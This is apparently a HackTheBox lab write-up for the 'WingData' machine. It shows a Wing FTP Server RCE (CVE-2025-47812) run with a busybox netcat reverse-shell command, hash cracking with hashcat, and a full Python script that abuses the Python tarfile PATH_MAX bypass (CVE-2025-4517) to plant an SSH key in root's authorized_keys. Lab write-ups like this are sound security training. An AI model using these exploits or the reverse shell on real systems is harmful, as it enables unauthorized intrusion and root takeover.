# WingData - HackTheBox Writeup

**Difficulty:** Medium
**OS:** Linux
**IP:** 10.129.x.x

## TL;DR

1. Find Wing FTP Server on a subdomain
2. Exploit CVE-2025-47812 (NULL byte injection + Lua RCE) to get a shell
3. Crack the user's password from the FTP config and SSH in
4. Abuse a sudo script that extracts tar files using CVE-2025-4517 (PATH_MAX bypass)
5. Write SSH key to root's authorized_keys and get root

---

## Recon

Starting with the usual nmap scan:

```bash
nmap -sCV 10.129.x.x
```

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.2p1 Debian
80/tcp open  http    Apache httpd 2.4.66
```

Not much to see - just SSH and a web server. Checking out the website at `http://10.129.x.x`, we find a company page for "WingData" with a link to a "Client Portal" pointing to `ftp.wingdata.htb`.

After adding both `wingdata.htb` and `ftp.wingdata.htb` to `/etc/hosts`, we discover:

**Wing FTP Server v7.4.3** running on the subdomain.

---

## User Flag

### Finding the Vulnerability

A quick search for "Wing FTP Server 7.4.3 exploit" leads us to **CVE-2025-47812** - a nasty bug affecting versions before 7.4.4.

The vulnerability is a NULL byte injection combined with Lua code execution. Basically:
- Wing FTP has a web admin panel
- There's an endpoint that's supposed to only accept certain file extensions
- By injecting a NULL byte (`%00`), you can bypass the extension check
- Then you can execute arbitrary Lua code on the server

### Getting a Shell

Using the exploit from exploit-db (52347):

```bash
python3 CVE-2025-47812.py -u http://ftp.wingdata.htb -c 'busybox nc <YOUR_IP> 4444 -e sh' -v
```

Set up a listener first:
```bash
nc -lvnp 4444
```

And we get a shell as the `wingftp` user!

### Finding Credentials

Poking around the Wing FTP installation directory, we find user configuration files:

```bash
cat /opt/wftpserver/Data/1/users/wacky.xml
```

Inside there's a password hash:
```
32940defd3c3ef70a2dd44a5301ff984c4742f0baae76ff5b8783994f8a503ca
```

Wing FTP uses SHA256 with the salt "WingFTP". We can crack this with hashcat:

```bash
# Format: hash:salt
echo "32940defd3c3ef70a2dd44a5301ff984c4742f0baae76ff5b8783994f8a503ca:WingFTP" > hash.txt
hashcat -m 1410 hash.txt /usr/share/wordlists/rockyou.txt
```

**Cracked password:** `!#7Blushing^*Bride5`

### SSH Access

```bash
ssh wacky@10.129.x.x
# Password: !#7Blushing^*Bride5
```

```bash
cat ~/user.txt
```

**User Flag:** `<REDACTED>`

---

## Root Flag

### Enumeration

First thing to check - what can we run as root?

```bash
sudo -l
```

```
User wacky may run the following commands on wingdata:
    (root) NOPASSWD: /usr/local/bin/python3 /opt/backup_clients/restore_backup_clients.py *
```

Interesting! Let's look at this script:

```python
# Key parts of restore_backup_clients.py
BACKUP_BASE_DIR = "/opt/backup_clients/backups"
STAGING_BASE = "/opt/backup_clients/restored_backups"

# Validates backup filename - must match backup_XXXX.tar
def validate_backup_name(filename):
    if not re.fullmatch(r"^backup_\d+\.tar$", filename):
        return False

# Extracts using filter="data" - supposed to be safe!
with tarfile.open(backup_path, "r") as tar:
    tar.extractall(path=staging_dir, filter="data")
```

The script:
1. Takes a tar file from the backups directory
2. Extracts it to a staging directory
3. Uses `filter="data"` which is Python's "safe" extraction mode

The `filter="data"` option was added in Python 3.12 to prevent tar extraction attacks like path traversal. Sounds secure, right?

### The Vulnerability - CVE-2025-4517

Checking Python version:
```bash
python3 --version
# Python 3.12.3
```

Here's where it gets fun. There's a vulnerability (CVE-2025-4517 / GHSA-hgqp-3mmf-7h8f) affecting Python 3.12.0 through 3.12.10.

**The bug:** When Python's `os.path.realpath()` tries to resolve a path longer than PATH_MAX (4096 bytes on Linux), it silently fails instead of raising an error. The `filter="data"` security check uses `realpath()` to validate paths, so if we can make it fail, we bypass the security!

### The Exploit

The trick is to create a tar file with:
1. A bunch of directories with really long names (247 characters each)
2. Symlinks at each level that point to these long directories
3. A final symlink that, when resolved, exceeds 4096 characters
4. Use this to escape the extraction directory and write anywhere we want

Here's the exploit script:

```python
import tarfile
import os
import io

comp = 'd' * 247  # Long directory name
steps = "abcdefghijklmnop"  # 16 levels
path = ""

with tarfile.open("backup_1001.tar", mode="w") as tar:
    # Create the long path structure
    for i in steps:
        # Create directory with long name
        a = tarfile.TarInfo(os.path.join(path, comp))
        a.type = tarfile.DIRTYPE
        tar.addfile(a)

        # Create symlink pointing to it
        b = tarfile.TarInfo(os.path.join(path, i))
        b.type = tarfile.SYMTYPE
        b.linkname = comp
        tar.addfile(b)
        path = os.path.join(path, comp)

    # Create the "overflow" symlink - this is where the magic happens
    # When resolved, this path exceeds PATH_MAX!
    linkpath = os.path.join("/".join(steps), "l"*254)
    l = tarfile.TarInfo(linkpath)
    l.type = tarfile.SYMTYPE
    l.linkname = "../" * len(steps)  # Points back to extraction root
    tar.addfile(l)

    # Symlink that escapes to /root/.ssh/authorized_keys
    e = tarfile.TarInfo("escape")
    e.type = tarfile.SYMTYPE
    e.linkname = linkpath + "/../../../../../root/.ssh/authorized_keys"
    tar.addfile(e)

    # Hardlink to our escape symlink
    f = tarfile.TarInfo("flaglink")
    f.type = tarfile.LNKTYPE
    f.linkname = "escape"
    tar.addfile(f)

    # Finally, overwrite with our SSH key!
    content = b"ssh-rsa AAAAB3NzaC1yc2EAAAA... your-public-key-here\n"
    c = tarfile.TarInfo("flaglink")
    c.type = tarfile.REGTYPE
    c.size = len(content)
    tar.addfile(c, fileobj=io.BytesIO(content))
```

### Exploitation

1. Generate the malicious tar on your attack machine
2. Copy it to the target:
```bash
scp backup_1001.tar wacky@10.129.x.x:/opt/backup_clients/backups/
```

3. Run the vulnerable script as root:
```bash
sudo /usr/local/bin/python3 /opt/backup_clients/restore_backup_clients.py -b backup_1001.tar -r pwned
```

4. SSH in as root:
```bash
ssh -i ~/.ssh/id_rsa root@10.129.x.x
```

```bash
cat /root/root.txt
```

**Root Flag:** `<REDACTED>`

---

## Lessons Learned

1. **Wing FTP Server** - Keep your software updated! The NULL byte injection was a classic bug that shouldn't exist in 2025.

2. **Python's tarfile "security"** - Even "safe" extraction modes can have bugs. The PATH_MAX bypass is a great example of how edge cases can break security assumptions.

3. **Password Reuse** - The FTP password worked for SSH. Users gonna user.

4. **Sudo Misconfigurations** - Running scripts as root with wildcards is always risky, even if the script itself looks secure.

---

## Tools Used

- nmap
- Python 3
- hashcat
- CVE-2025-47812 exploit
- CVE-2025-4517 / GHSA-hgqp-3mmf-7h8f PATH_MAX bypass

## References

- https://nvd.nist.gov/vuln/detail/CVE-2025-47812
- https://nvd.nist.gov/vuln/detail/CVE-2025-4517
- https://github.com/google/security-research/security/advisories/GHSA-hgqp-3mmf-7h8f
- https://www.exploit-db.com/exploits/52347
